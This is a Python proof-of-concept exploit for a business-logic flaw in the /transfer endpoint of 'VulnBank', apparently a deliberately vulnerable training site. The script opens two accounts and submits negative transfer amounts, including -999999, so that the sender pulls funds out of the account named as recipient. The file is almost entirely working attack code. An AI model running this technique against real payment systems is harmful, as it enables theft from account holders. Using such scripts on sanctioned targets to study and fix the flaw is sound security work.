#!/usr/bin/env python3
"""
Show the business-logic flaw in VulnBank's /transfer endpoint.

A transfer is supposed to move a positive amount from your account to a
recipient. The handler never checks the sign of the amount, so a *negative*
amount flips the direction: your balance goes up, and the account you named as
the recipient goes down. In effect a negative transfer "pulls" money out of any
account number you choose.

This script proves it with two accounts you create yourself:
  - a baseline positive transfer (money leaves the sender, as expected)
  - a negative transfer (money flows the wrong way - the sender gains)

Authorized use only: a sanctioned training target. Both accounts are ones you
create here; this does not touch anyone else's money.

Example:
    python3 transfer_logic.py --base https://vulnbank.org
"""

import argparse
import json
import secrets
import urllib.request
import urllib.error


def call(base_url, path, payload=None, token=None):
    """GET or POST JSON (POST when payload is given). Return the parsed body."""
    url = base_url.rstrip("/") + path
    headers = {"User-Agent": "day07-transfer-logic"}
    data = None
    if payload is not None:
        data = json.dumps(payload).encode()
        headers["Content-Type"] = "application/json"
    if token:
        headers["Authorization"] = f"Bearer {token}"
    request = urllib.request.Request(url, data=data, headers=headers)
    try:
        with urllib.request.urlopen(request, timeout=20) as response:
            return json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as error:
        try:
            return json.loads(error.read() or b"{}")
        except json.JSONDecodeError:
            return {}


def open_account(base_url, password, balance):
    """Register an account with a starting balance, log in, return its details."""
    username = f"bl_{secrets.token_hex(3)}"
    registration = call(base_url, "/register",
                        {"username": username, "password": password, "balance": balance})
    user_id = registration.get("debug_data", {}).get("user_id")
    account_number = registration.get("debug_data", {}).get("account_number")
    token = call(base_url, "/login",
                 {"username": username, "password": password}).get("token")
    return {"user_id": user_id, "account": account_number, "token": token}


def balance_of(base_url, account, token):
    """Read an account's current balance back from the server."""
    body = call(base_url, f"/api/v3/user/{account['user_id']}", token=token)
    return body.get("user", {}).get("balance")


def main():
    parser = argparse.ArgumentParser(description="Transfer business-logic PoC for VulnBank.")
    parser.add_argument("--base", required=True)
    args = parser.parse_args()
    password = "Testpass123!"

    print("[1] opening two accounts (both yours), $1000 each")
    sender = open_account(args.base, password, 1000)
    victim = open_account(args.base, password, 1000)
    token = sender["token"]

    def show(label):
        s = balance_of(args.base, sender, token)
        v = balance_of(args.base, victim, token)
        print(f"    {label:<26} sender={s}  other={v}")

    show("start")

    print("\n[2] normal transfer: +100 sender -> other (expected: sender loses)")
    call(args.base, "/transfer", {"to_account": victim["account"], "amount": 100}, token)
    show("after +100")

    print("\n[3] negative transfer: -500 'to' other (the bug)")
    call(args.base, "/transfer", {"to_account": victim["account"], "amount": -500}, token)
    show("after -500")

    print("\n[4] overdraft check still runs - on the WRONG account:")
    result = call(args.base, "/transfer",
                  {"to_account": victim["account"], "amount": -999999}, token)
    print(f"    pulling more than the other account holds -> {result.get('message')}")

    start_sender = 1000
    final_sender = balance_of(args.base, sender, token)
    if final_sender > start_sender:
        print("\nRESULT: VULNERABLE - a negative amount reverses the transfer, "
              "so the sender can pull funds from any account number.")
    else:
        print("\nRESULT: sender did not gain - endpoint may be fixed")


if __name__ == "__main__":
    main()
